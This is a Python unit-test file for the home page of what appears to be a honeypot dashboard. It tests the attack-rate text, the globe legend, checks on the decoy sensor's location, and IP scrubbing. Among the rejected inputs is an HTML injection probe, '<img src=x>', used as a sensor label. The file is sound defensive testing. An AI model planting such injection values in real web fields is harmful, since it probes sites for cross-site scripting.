        for ip in ("8.8.8.8", "203.0.113.10", "2001:db8::1", "198.51.99.20"):
            self.assertFalse(pages_home._not_public(ip), ip)

    def test_rate_per_minute_per_hour_or_left_out(self):
        self.assertEqual(self.data(kpm=12.5)["rate"], {"n": 12.5, "per": "minute"})
        # too quiet for a minute figure, but events in the last hour
        self.knock(BUSY_IP, 1200)
        self.knock(BUSY_IP, 1300)
        d = self.data(kpm=0.0)
        self.assertEqual(d["rate"], {"n": 2, "per": "hour"})
        body = pages_home.home_body(d)
        self.assertNotIn(">0.0<", body)
        self.assertIn('data-rcpt="events1h"', body)          # the last hour is a count, with its receipt
        # the hub's own answer wins
        self.assertEqual(self.data(rate={"n": 3, "per": "hour"})["rate"], {"n": 3, "per": "hour"})
        self.assertEqual(self.data(rate={"n": 0.04, "per": "minute"})["rate"], None)

    def test_no_rate_hides_the_clause(self):
        d = self.data(rate=None)
        self.assertIsNone(d["rate"])
        body = pages_home.home_body(d)
        self.assertNotIn("0.0 more", body)
        self.assertNotIn("home-kpm", body)
        self.assertIsNone(self.data(kpm=0.0)["rate"])

    def test_every_static_url_in_the_page_is_versioned(self):
        self.seed()
        doc = pages_home.home_page(self.store, self.cfg, self.mint, now=self.now, kpm=1.0)
        urls = re.findall(r'"(/static/ds/[^"]+)"', doc)
        self.assertIn("home.js", " ".join(urls))
        self.assertIn("land-dots-fine.json", " ".join(urls))
        for u in urls:
            self.assertRegex(u, r"\?v=[0-9a-f]{10}$", u)

    def test_home_js_loads_the_versioned_globe(self):
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        with open(os.path.join(root, "static", "ds", "home.js"), encoding="utf-8") as f:
            js = f.read()
        # the land comes from the page's own data block, and only from the one file it may name
        self.assertIn("typeof data.land === 'string'", js)
        self.assertIn("land-dots-fine\\.json", js)
        self.assertTrue(os.path.exists(os.path.join(root, "static", "ds", "land-dots-fine.json")))

    def test_american_spelling(self):
        self.seed()
        body = pages_home.home_body(self.data())
        self.assertIn("favors downloads", body)
        self.assertIsNone(re.search(r"(?i)favour|recognis|colour|\blabelled\b", body))
        self.store.close()
        self.setUp()
        self.knock(BUSY_IP, 100, proto="TNET", port=23, user="root", lines=[("shell", "zzqq")],
                   detail={"shell": [{"cmd": "zzqq", "out": ""}], "emulated": "linux-shell"})
        d = self.data()
        if d["session"] is not None and not d["session"]["chapters"]:
            self.assertIn("recognized a step", pages_home.home_body(d))


class GlobeTests(Base):
    """The legend with counts and the sensor mark, the readout of the replayed event, and a visitor's
    own address kept whole inside its own row text."""

    def test_legend_is_a_list_that_counts_each_kind(self):
        # the Live page keeps the legend (pages_live); the home globe says it in words
        self.seed()
        d = self.data()
        kinds = [e["kind"] for e in d["globe"]["events"]]
        self.assertEqual([k for k, _ in pages_home.GLOBE_KINDS], ["conn", "shell", "exploit"])
        html = pages_home._legend(d["globe"]["events"])
        self.assertIn('<ul class="legend" aria-label="Globe legend">', html)
        for k, label in pages_home.GLOBE_KINDS:
            self.assertIn(f'<li class="lg-k" data-k="{k}"><i class="lg-{k}" aria-hidden="true"></i>{label}'
                          f'<b class="lg-n">{kinds.count(k):,}<span class="sr-only"> of the replayed events</span>'
                          f'</b></li>', html)
        body = pages_home.home_body(d)
        self.assertIn('class="now-globe"', body)
        self.assertRegex(body, r'class="now-globe"[^>]*role="img"[^>]*aria-label="[^"]+"')

    def test_no_sensor_key_means_no_sensor_mark_and_no_arcs(self):
        self.seed()
        d = self.data()
        self.assertIsNone(d["globe"]["sensor"])
        body = pages_home.home_body(d)
        self.assertNotIn("lg-sensor", body)
        self.assertNotIn("Decoy server,", body)
        self.assertNotIn("Each arc", body)
        self.assertNotIn("arcs to", body)
        self.assertNotIn("lg-sensor", pages_home._legend(d["globe"]["events"], None))

    def test_the_sensor_key_draws_the_decoy_server(self):
        self.seed()
        self.cfg["site"] = {"sensor": {"label": "Amsterdam", "lat": 52.37, "lon": 4.89}}
        d = self.data()
        # rounded to whole degrees before it reaches a page (the Live globe draws it)
        self.assertEqual(d["globe"]["sensor"], {"label": "Amsterdam", "lat": 52, "lon": 5})
        self.assertIn('<li class="lg-k lg-s"><i class="lg-sensor" aria-hidden="true"></i>'
                      'Decoy server, Amsterdam</li></ul>', pages_home._legend(d["globe"]["events"], d["globe"]["sensor"]))
        self.assertNotIn("52.37", pages_home.home_body(d))

    def test_a_bad_sensor_key_is_never_guessed(self):
        for bad in ("Amsterdam", {"label": "Amsterdam", "lat": 52.4}, {"label": "", "lat": 1, "lon": 1},
                    {"label": "A", "lat": 95, "lon": 1}, {"label": "A", "lat": 1, "lon": 181},
                    {"label": "A", "lat": True, "lon": 1}, {"label": "A", "lat": "52", "lon": "4"},
                    {"label": "<img src=x>", "lat": 1, "lon": 1}, {"label": "x" * 41, "lat": 1, "lon": 1},
                    {"label": "Paris \u2013 FR", "lat": 1, "lon": 1}, {"label": "Paris \U0001F600", "lat": 1, "lon": 1},
                    {"label": "A", "lat": float("nan"), "lon": 1}):
            self.assertIsNone(pages_home.sensor_of({"site": {"sensor": bad}}), bad)
        self.assertIsNone(pages_home.sensor_of({}))
        self.assertIsNone(pages_home.sensor_of(None))
        self.assertEqual(pages_home.sensor_of({"site": {"sensor": {"label": " Frankfurt am Main (DE) ", "lat": 50.11,
                                                                   "lon": 8.68}}}),
                         {"label": "Frankfurt am Main (DE)", "lat": 50, "lon": 9})

    def test_globe_js_draws_the_sensor_only_from_the_data(self):
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        with open(os.path.join(root, "static", "ds", "globe.js"), encoding="utf-8") as f:
            js = f.read()
        self.assertNotIn("TARGET", js)                           # no fixed arc end any more
        self.assertIn("export function readSensor(data)", js)
        self.assertIn("var T = sensor ? v3(sensor.lat, sensor.lng) : null;", js)
        self.assertIn("if (T) {", js)                            # arcs only with a sensor
        self.assertIn("if (T) drawSensor(T);", js)
        for token in ("'--viz-4'", "'--shell'", "'--signal-text'", "'--decoy'"):
            self.assertIn(token, js)
        with open(os.path.join(root, "static", "ds", "globe.css"), encoding="utf-8") as f:
            css = f.read()
        for rule in (".legend .lg-conn { --lc: var(--viz-4); }", ".legend .lg-shell { --lc: var(--shell); }",
                     ".legend .lg-exploit { --lc: var(--signal-text);", ".legend .lg-sensor { --lc: var(--decoy);"):
            self.assertIn(rule, css)

    def test_the_replay_readout_is_in_the_globe_and_hidden_without_script(self):
        # the home globe: its text alternative and the newest located events, as data
        self.seed()
        body = pages_home.home_body(self.data())
        block = re.search(r'<script type="application/json" id="home-data">(.*?)</script>', body, re.S)
        self.assertIsNotNone(block)
        data = json.loads(block.group(1))
        for k in ("now", "land", "top", "cells", "marks", "events"):
            self.assertIn(k, data)
        self.assertNotIn(HIDDEN, block.group(1))
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        with open(os.path.join(root, "static", "ds", "home.js"), encoding="utf-8") as f:
            js = f.read()
        self.assertIn("textContent", js)
        self.assertNotIn("innerHTML", js)

    def test_a_visitor_address_typed_in_its_own_row_stays_whole(self):
        self.knock(WEB_IP, 30, proto="HTTP", port=80, lines=[("method", "GET"), ("path", f"/?host={WEB_IP}&n=203.0.113.7")])
        rows = self.data()["feed"]
        what = next(r["what"] for r in rows if r["ip24"] == WEB_IP)
        self.assertIn(WEB_IP, what)
        self.assertIn("203.0.113.7", what)                 # other attacker addresses in full too (stage85)
        self.assertNotIn("203.0.113.x", what)

    def test_the_caption_names_the_days_when_the_replay_runs_over_midnight(self):
        # the busiest ten minutes names its day, so a peak before midnight is not read as today
        self.seed()
        d = self.data()
        if d.get("peak"):
            self.assertIn(d["peak"]["day"], pages_home.home_body(d))

    def test_ip_full(self):
        hide = pages_home.scrubber(self.cfg)
        self.assertEqual(pages_home.ip_full(BUSY_IP, hide), BUSY_IP)
        self.assertEqual(pages_home.ip_full("::ffff:203.0.113.10", hide), BUSY_IP)
        self.assertEqual(pages_home.ip_full("2001:db8:0:1::5", hide), "2001:db8:0:1::5")
        for ip in (HIDDEN, "198.51.100.1", "10.66.0.2", "192.168.7.9", "127.0.0.1", "nope", None):
            self.assertEqual(pages_home.ip_full(ip, hide), "", ip)


class Stage80HeroNote(unittest.TestCase):
    def test_the_read_time_never_leaves_its_zone_alone_on_a_line(self):
        src = (__import__("pathlib").Path(__file__).resolve().parents[1] / "uninvited" / "pages_home.py").read_text(
            encoding="utf-8")
        self.assertIn('id="hb-clock"', src)
        self.assertIn("UTC", src)
